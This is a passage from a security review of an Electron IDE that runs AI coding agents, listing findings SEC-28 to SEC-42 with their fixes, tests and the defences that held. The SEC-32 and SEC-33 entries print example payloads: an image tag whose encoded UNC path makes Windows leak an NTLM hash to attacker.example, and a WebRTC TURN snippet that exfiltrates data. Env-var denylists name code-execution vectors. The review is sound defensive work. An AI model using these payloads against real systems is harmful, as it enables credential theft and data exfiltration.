`--mcp-config`, `--add-dir`, `--plugin-dir`, `--plugin-url`, `--tools`, `--allowed-tools` and
`--disallowed-tools` (kebab aliases), and `--safe-mode`/`--restricted`. See
`packages/agent-core/src/args.ts:191-215`. **Fix:** reserve them, or at least the ones that change
settings sources or MCP configuration.
**Status:** **fixed.** Reserved, with all their values (variadic flags too) and case or `_`
spellings: `--settings`, `--setting-sources`, `--strict-mcp-config`, `--mcp-config`, `--add-dir`,
`--plugin-dir`, `--plugin-url`, `--tools`, `--allowed-tools`/`--allowedTools`,
`--disallowed-tools`/`--disallowedTools`, `--agents`, `--agent`, the system-prompt flags,
`--safe-mode`, `--restricted`, `--bare`, `--inherit-permission-mode`, `--fork-session`, besides the
existing permission flags. File: `packages/agent-core/src/args.ts`. Test: `args.test.ts`.

## Follow-up scan of the fixes (2026-11-24)

An automated scan of the committed fixes found four more gaps. All four are fixed, with tests in
`test/security/custom-model-env.test.ts`, `packages/agent-core/src/args.test.ts` and
`apps/desktop/src/main/security/confirm.test.ts`.

### SEC-28 (high) A custom model's `extraEnv` reaches the agent env with no limits or confirmation

`customModelEnv` copied every well-formed `extraEnv` name into the agent's process env, and
`settings.saveCustomModel` (or a raw `settings.update` of `models.custom`) stored any env without a
confirmation. A compromised renderer, or a careless edit, could set `NODE_OPTIONS`, `PATH`,
`*_PROXY`, `LD_*`/`DYLD_*`, `ELECTRON_*`, `CLAUDE_CODE_*` or `ANTHROPIC_*` overrides: code
execution in the agent, or its traffic sent elsewhere.
**Status:** **fixed.** A custom model may set only the env names on `MODEL_ENV_ALLOW_LIST` in
agent-core, matched exactly (a first denylist version was replaced, because a scan found names it
missed: `OPENSSL_*`, `GCONV_PATH`, `LESSOPEN`, `MANPAGER`, `TERMINFO`, `IFS`, `PS4`, `LUA_*`,
`GOOGLE_APPLICATION_CREDENTIALS`, …). The list holds documented model and provider settings only:
`AWS_REGION`, `AWS_DEFAULT_REGION`, `AWS_PROFILE`, `ANTHROPIC_SMALL_FAST_MODEL_AWS_REGION`,
`CLOUD_ML_REGION`, `ANTHROPIC_VERTEX_PROJECT_ID`, `VERTEX_REGION_<MODEL>`,
`ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL`, `ANTHROPIC_SMALL_FAST_MODEL`,
`CLAUDE_CODE_SUBAGENT_MODEL` (an agent's subagent-model strategy still wins),
`CLAUDE_CODE_MAX_OUTPUT_TOKENS`, `MAX_THINKING_TOKENS`, `DISABLE_PROMPT_CACHING`.
`ANTHROPIC_BASE_URL`, `ANTHROPIC_MODEL`, `ANTHROPIC_AUTH_TOKEN` and `CLAUDE_CODE_USE_BEDROCK`/`_VERTEX`
are set only by oIDE from the record's fields. Values are checked too (`isAllowedModelEnvEntry`),
because a region or id that ends up in a hostname (`evil.example.com/`) could still redirect
Bedrock or Vertex: regions `^[a-z0-9]+(-[a-z0-9]+)*$`, GCP project ids
`^[a-z][a-z0-9-]{4,28}[a-z0-9]$`, AWS profiles `^[A-Za-z0-9_+=,.@-]{1,64}$`, token counts digits up
to 1,000,000, model names `^[A-Za-z0-9._:[\]-]{1,128}$`, switches `0`/`1`/`true`/`false`. Main
refuses any other name or value at save time (`invalid_input`, the message lists the allowed
names), and `customModelEnv` drops it at launch with a warning; both use the same check. A model whose base URL, provider or `extraEnv` changes (a
new model too) needs a native confirmation in main (`confirmExecSettings`), which shows the
provider, base URL and env, secret-looking values as names only. Files:
`packages/agent-core/src/args.ts`, `apps/desktop/src/main/handlers/settings.ts`.

### SEC-29 (medium) The CLI path confirmation is skipped for paths picked for other purposes

`confirmExecSettings` skipped the CLI path confirmation when the path was in `services.picked`,
which also holds paths picked for an artifact import, a folder extension or a project. A renderer
could ask for a file pick for one purpose and use the path as the CLI.
**Status:** **fixed.** A separate main-owned set, `services.pickedCli`, is filled only by the new
`dialog.pickCli` command (Settings › Claude Code › CLI path › Browse…). Only a path in it skips the
confirmation, and only once; every other CLI path change asks. Files: `handlers/dialog.ts`,
`handlers/settings.ts`, `services/core.ts`, `packages/protocol/src/ipc.ts`, `ClaudeCodeSection.tsx`.

### SEC-30 (medium) A model key is bound only to the endpoint origin

The SEC-09 binding covered the origin only, so a changed `extraEnv` (a proxy,
`NODE_TLS_REJECT_UNAUTHORIZED`, `NODE_EXTRA_CA_CERTS`) could still let the key leave on its way to
the same origin.
**Status:** **fixed.** `security/model-keys.ts` binds the key to a SHA-256 of origin, provider and
the whole sorted `extraEnv` (`model:<id>:binding`), stored at save time, and releases it only while
that hash matches; `saveCustomModel` deletes the key when the binding changes without a new key.
Keys stored with the old origin-only binding are not released and must be entered again. Together
with the SEC-28 allow-list.

### SEC-31 (medium) Native confirmations can be spoofed with crafted values

The confirmation texts interpolated names, base URLs, env values, the CLI path, extra flags and
extension or custom-tool command lines as they came. A value with newlines, Unicode line
separators or bidi controls could add fake lines ("Endpoint: https://trusted…") or reorder text,
and the custom model text clipped values, so a long name or URL could push the real origin out of
view.
**Status:** **fixed.** `safeDialogText()` in `security/confirm.ts` shows every control character,
DEL, C1 control, Unicode line or paragraph separator, bidi embedding, override or isolate,
zero-width character and BOM as a visible escape (`\n`, `\u{202e}`), and truncates only when
asked, from the middle. Every `confirmNative` caller escapes each interpolated value (custom
models, CLI path, extra flags, folder and git extensions, custom tools, git URLs); only display
names are shortened. `confirmNative` also escapes title, message and label and each detail line,
as defence in depth. A custom model's base URL must be `http(s)` without `user:password@`
(refused at save time), and the dialog shows `new URL(baseUrl).origin` in full on its own
`Endpoint:` line before anything else. Files: `security/confirm.ts`, `handlers/settings.ts`,
`services/extensions.ts`.

## Round 2 (2026-11-25)

A second adversarial pass over everything merged since round 1: extension UI contributions
(`oide-ext://`, panel iframes and the postMessage bridge, extension settings, themes, techniques,
deploy targets, artifact types), the artifact editors (Excalidraw, Monaco, rename, delete,
version compare, `baseVersion` conflicts, `artifacts.changed`), reliability (crash recovery,
error reports, rotating redacted logs, crash reporter, DB recovery, cleanup queue, Diagnostics,
`app.*`), the updater, the release and CI workflows with `tools/fake-claude/record.mjs`,
`settings.forProject`, the custom-model env allow-list, `safeDialogText` and the keymap. Every
IPC command added since round 1 (`app.*`, `updates.*`, `dialog.pickCli`, `settings.forProject`,
`extensions.uiUrl`/`panelMessage`/`settings`/`setSetting`/`runDeployTarget`, `artifacts.rename`,
`artifacts.save` with `baseVersion`, `review.addComment` with `side`) was checked against
`packages/protocol/src/ipc.ts` for validation, path guards and native confirmation. In this round
the reviewer also fixed what it found. The PoC tests are `test/security/round2-*.test.ts`; each one
failed before its fix (shown for SEC-32 and SEC-33 against the real code and Electron 45).

**Counts:** 0 critical, 0 high, 3 medium, 8 low. All mediums are fixed; 5 lows are fixed and 3
are accepted or documented.

**Regression check:** every round-1 PoC still passes on merged main (`test/security/*.test.ts`,
no `it.fails` left). Spot checks of the code paths found no merge damage: SEC-01
(`early-env.ts` is still the first import of `index.ts`; `buildLaunch` sets the env var),
SEC-02 (`--setting-sources user --strict-mcp-config` for untrusted launches), SEC-03 (`Git.run`
trust resolver and overrides), SEC-05 (`terminal.create` strict schema, project/worktree roots),
SEC-08 (`ProjectsService.mayOpen` before any git), SEC-16 (`${OIDE_MCP_HANDSHAKE}` placeholders),
SEC-28 (`MODEL_ENV_ALLOW_LIST` and value checks), plus the window flags, the IPC sender check and
`hardenApp`.

### SEC-32 (medium) Preview and panel URLs can make main open a UNC path (NTLM hash leak)

- **Attack:** `resolveArtifactUrl` and `resolveExtensionUrl` decode the URL path and call
  `realpathSync(resolve(dir, rel))` before checking that the result sits inside the folder.
  `%5C` decodes to `\`, so `<img src="/%5C%5Cattacker.example%5Cshare%5Cx.png">` in an untrusted
  repo's design artifact (`img-src 'self'` allows it) makes main resolve
  `\\attacker.example\share\x.png`. On Windows that is an outbound SMB connection carrying the
  user's NTLM hash, and `\Windows\…`-style paths give a file-existence oracle for the whole disk.
  The same works from any extension panel and from a dev-server page inside the Browser preview
  panel. Checked on Electron 45: Chromium hands `oide-artifact://a1/%5C%5Cattacker.example%5C…`
  to the protocol handler unchanged.
- **PoC:** `test/security/round2-protocol-paths.test.ts` (spies on `realpathSync`/`statSync`).
- **Status:** **fixed.** Both resolvers refuse a backslash in the decoded path and anything not
  lexically inside the folder before the file system is touched; the realpath checks stay as the
  second line. Files: `services/core.ts`, `services/extension-ui.ts`.

### SEC-33 (medium) WebRTC still reaches the network from previews and panels (SEC-18 incomplete)

- **Attack:** SEC-18 set `disable_non_proxied_udp`, which only removes UDP. On Electron 45 a
  sandboxed iframe running `new RTCPeerConnection({ iceServers: [{ urls:
  'turn:<host>:443?transport=tcp', username: '<data>' }], iceTransportPolicy: 'relay' })` opened
  TCP connections to the TURN host (5 connections to a listener on a LAN address in the
  experiment). CSP does not cover WebRTC (`connect-src 'none'` and even `webrtc 'block'` had no
  effect). So an untrusted repo's design artifact or any extension panel could send what it shows
  (artifact content, panel data) to any host, despite "no network at all".
- **PoC:** `test/security/round2-network.test.ts`; the Electron experiment is described there.
- **Status:** **fixed.** `hardenApp` gives the default session (app window, previews, panels; the
  updater uses its own `electron-updater` session) a fixed proxy that does not exist
  (`NO_NETWORK_PROXY`, `http://127.0.0.1:9`, no direct fallback). The same experiment then saw 0
  connections to the LAN address, while loopback (dev server, Browser preview's localhost frames)
  stays direct because Chromium bypasses loopback implicitly. Nothing the window shows may load
  remote content anyway (CSP). Residual: `<link rel="dns-prefetch">` was not tested. Files:
  `security/hardening.ts`, `index.ts` (awaits it).

### SEC-34 (medium) Workflows use third-party actions by tag; release builds restore a cache

- **Attack:** every workflow used `pnpm/action-setup@v4`, `actions/*@v4` and
  `github/codeql-action/*@v3`. The release job has `contents: write` and the signing secrets in its
  later steps' env; a re-pointed tag (hijacked maintainer account) runs in that job before them and
  can replace the toolchain, then sign and upload a backdoored installer that auto-update offers.
  The release jobs also restored the pnpm store from the Actions cache. No workflow uses
  `pull_request_target` or `workflow_run`, no `run:` step expands `github.event.*` or
  `github.head_ref`, the self-hosted jobs run only on schedule or dispatch, and `record.mjs` runs
  the CLI with the allow-listed env and reads no credential file (all checked, all fine).
- **PoC:** `test/security/round2-workflows.test.ts`.
- **Status:** **fixed.** Every `uses:` is pinned to a commit SHA with a `# vN` comment (Dependabot's
  `github-actions` ecosystem keeps both current), and release jobs no longer use `cache: pnpm`.
  Files: `.github/workflows/*.yml`.

### SEC-35 (low) Renderer error reports can forge log entries and flood the log

`app.reportError` writes the renderer's `screen`, message and stack (about 18 KB, no rate limit),
and the logger kept their line breaks, so a report could add lines that look like real entries
(`2026-… ERROR [main] …`) in a log a user pastes into an issue. The formatter also printed only
`stack` for any object that had one, dropping the report's name and message.
**Status:** **fixed.** Continuation lines (`\n`, `\r`, U+0085, U+2028, U+2029) are indented, so only
real entries start in column 0; only `Error` instances print as their stack; at most 20 reports a
minute are written. Files: `reliability/{logger,redact}.ts`, `handlers/app.ts`. PoC:
`round2-logs.test.ts`.

### SEC-36 (low) Untrusted project techniques can ride on a default-on technique id

A launch picks techniques by id, and `forProject` appended the repo's `.oide/techniques.json`
without checking ids. A technique reusing `review` (on by default) or an extension's
`ext:<name>:<id>` reached every agent's first message, although untrusted project techniques are
meant to start off. **Status:** **fixed.** `forProject` drops project techniques whose id is a
global one or starts with `ext:`. File: `packages/store/src/settings.ts`. PoC: `round2-misc.test.ts`.

### SEC-37 (low) `safeDialogText` missed characters that render as nothing

Soft hyphen, combining grapheme joiner, Hangul and Khmer fillers, Mongolian separators, deprecated
format characters, variation selectors, interlinear annotation marks and the tag block
(U+E0000…, an invisible copy of any ASCII text) passed through. **Status:** **fixed.** All are shown
as `\u{…}` escapes. File: `security/confirm.ts`. PoC: `round2-misc.test.ts`.

### SEC-38 (low) The trust dialog showed the folder name and path unescaped

"Do you trust the files in …?" took the folder name and path as they were; a folder from a zip, or
any folder on macOS/Linux, can contain newlines or U+202E and fake another project's name or path.
**Status:** **fixed.** `trustPromptText` escapes both with `safeDialogText`. Files:
`security/confirm.ts`, `services/electron-platform.ts`. PoC: `round2-misc.test.ts`.

### SEC-39 (low) The renderer path guard realpaths UNC candidates

`isInside` realpaths the renderer's candidate before comparing it with the roots, so a compromised
renderer naming `\\host\share\x` in `files.*` made main connect to that host. **Status:**
**fixed.** On Windows a UNC or device candidate under a non-UNC root is refused first. File:
`security/paths.ts`. PoC: `round2-protocol-paths.test.ts`.

### SEC-40 (low) Unsigned Windows builds install updates without a publisher check

electron-updater checks the installer's Authenticode publisher only when `app-update.yml` names one,
which happens only for signed builds (`AZURE_SIGNING_PUBLISHER` or a certificate). Unsigned
releases rely on the sha512 in `latest.yml` from the same GitHub release over HTTPS, so whoever can
publish a release can ship any installer. Downgrades stay off (`allowDowngrade` is reset after
every channel change), downloads and installs need clicks, and unsigned macOS builds cannot install.
**Status:** **accepted** for unsigned betas; sign stable releases (see [packaging](packaging.md)).

### SEC-41 (low) An artifact viewer can pass an artifact to its own panels

An extension's artifact viewer gets the artifact's content even in a project where the extension
is off, and although viewers never reach host code, the viewer can `postMessage` it to a sibling
panel frame of the same extension, which forwards it to host code. That sidesteps SEC-23's
`artifacts.read` scoping. **Status:** **accepted.** Host code has full Node as the user (SEC-14)
and can read `.oide/artifacts/` from disk anyway; the viewer is only shown for artifacts whose
`type` names that extension.

### SEC-42 (low) Opt-in CLI compatibility recordings are uploaded as workflow artifacts

The self-hosted `cli-compat` session job (off unless `OIDE_CLI_COMPAT_SESSION` is set) uploads its
sanitized recording. Paths, ids, emails and tokens are replaced, but the CLI's `init` event still
lists the runner owner's MCP server, plugin, skill and agent names, readable by anyone who can read
the repository's Actions artifacts. **Status:** **documented;** check a recording before turning
the job on.

### Round 2: what held

- **Panel isolation:** frames are `sandbox="allow-scripts"` (opaque origin, no `window.oide`, no
  top navigation, popups or forms); the bridge accepts a message only from a registered frame's own
  `contentWindow` and forwards it under that frame's extension and panel id, so a panel cannot
  speak as another extension; siblings cannot navigate each other (sandboxed navigation flag), and
  a nested localhost page cannot reach the bridge or navigate its panel. Main checks the extension
  is on, the panel id and the size again. `oide-ext://` serves only the extension's own real files
  (`..`, `%2e%2e`, case, trailing dots, `:` streams, dot files, `node_modules`, symlinks out, unknown
  types all 404), origins are hashes of the name, panel CSP has `connect-src 'none'`, `'self'`
  scripts only and no frames except loopback for extensions that declare it.
- **Contributions:** themes set only four CSS variables to `#rrggbb`; extension techniques are off
  by default and only for extensions on in that project; setting descriptions are text; secret
  settings never cross IPC; deploy targets run only through `runDeployTarget` with a checked agent.
- **Artifact editors:** Markdown through DOMPurify; unsaved or older design versions in
  `srcdoc` with an empty sandbox (no scripts); Excalidraw with embeds off and links only through
  the main-side allow-list; Monaco models are text; saves are serialised per artifact and
  `baseVersion` conflicts are refused in main; rename changes only the title (the folder slug
  stays), and delete removes only the indexed folder (`rm` does not follow a symlinked folder).
- **Reliability:** logs, crash summaries and Diagnostics go through the Redactor (keychain reads,
  agent MCP secrets and secret env are registered); crash reports are off by default and never
  uploaded; the cleanup queue only holds worktree paths main scheduled (a process able to write
  userData already controls oIDE's database).
- **Updater:** no auto-download or auto-install, install needs `consent: true`, prerelease only on
  beta, downgrades off, release notes reduced to plain text, its own session.
- **Settings:** `settings.forProject` applies the default mode only for trusted projects and never
  bypass unless allowed; custom model env allow-list and value checks unchanged.

## What held

- **Window:** `contextIsolation`, `sandbox`, `nodeIntegration: false` (also subframes),
  `webviewTag: false`, `app.enableSandbox()`, navigation, redirect and `window.open` guards on
  every webContents, permissions denied except `clipboard-sanitized-write`, strict production CSP
  (`script-src 'self'`, no eval). Fuses: RunAsNode, NODE_OPTIONS and `--inspect` off, asar
  integrity, load only from asar.
- **IPC:** the IPC sender frame check, the preload allow-list and Zod on every input.
- **`files.*` path guard:** `..`, junctions, case, NUL, the NTFS `::$INDEX_ALLOCATION` trick and
  `.GIT` all resolve to the real `.git` and are refused.
- **Markdown:** DOMPurify configs in `Focus/components/Markdown.tsx` and `Artifacts/Preview.tsx`.
  Links never navigate, and images are blocked by CSP.
- **Artifact previews:** `sandbox="allow-scripts"` with no `allow-same-origin` (opaque origin, no
  `window.oide`), and the renderer has no `message` listener.
- **Marketplace tarballs:** SRI before extract; symlinks, hard links, `..`, absolute and `:` paths
  refused at inspect and at extract; size and entry limits; manifest name and version must match
  the index; tool risk cross-checked against the index.
- **`installFromGit`:** `--` before the URL, `protocol.file.allow=never`, no submodules, minimal
  env.
- **Manifest paths:** `resolveInside` with a realpath check.
- **oIDE MCP server:** 127.0.0.1 only, exact Host check (DNS rebinding), Origin check, 32-byte
  per-agent secret compared with `timingSafeEqual`, body cap. Permission answers only for the exact
  pending id of that agent; pending prompts deny on quit and on agent removal.
- **Loopback proxy:** loopback socket, Host and Origin checks; drops `authorization`, `cookie` and
  the agent secret before forwarding; `redirect: 'manual'`.
- **OAuth:** PKCE, `state` checked, loopback redirect on 127.0.0.1, and a dynamically registered
  client is bound to its redirect URI.
- **Import scan:** reads files read-only, keeps only `mcpServers`/`servers`, drops the rest at
  once, never logs file content, and never sends env or header values over IPC.
- **Bypass:** refused at spawn, on mode change and in `buildLaunch` when Allow Bypass is off, and
  always refused for `project-folder` agents. A resume after Allow Bypass is turned off is refused
  at launch. `.oide/config.json` cannot set bypass unless it is allowed; `git.reconcile` downgrades
  to `auto`.
- **Trust:** `.oide/setup`, allow rules, extension enablement and project techniques all respect
  trust (but see SEC-02 and SEC-12). Only the renderer can flip trust; there is no project-side
  path.
- **Credentials and hard rules:**
  - no code touches `~/.claude/.credentials.json` or the keychain item;
  - agent env comes from an allow-list;
  - custom model keys never cross IPC (`hasKey` only);
  - no `api.anthropic.com` calls, and `testCustomModel` refuses Anthropic hosts;
  - telemetry defaults to `false` and nothing sends any. (Since 2026-11-25 telemetry is opt-in and
    sent from main only, through a session limited to the Umami host; see [telemetry](telemetry.md).)
- **Agent output:** stream-json lines are Zod-parsed, and unknown control requests are answered
  with an error, never auto-allowed.
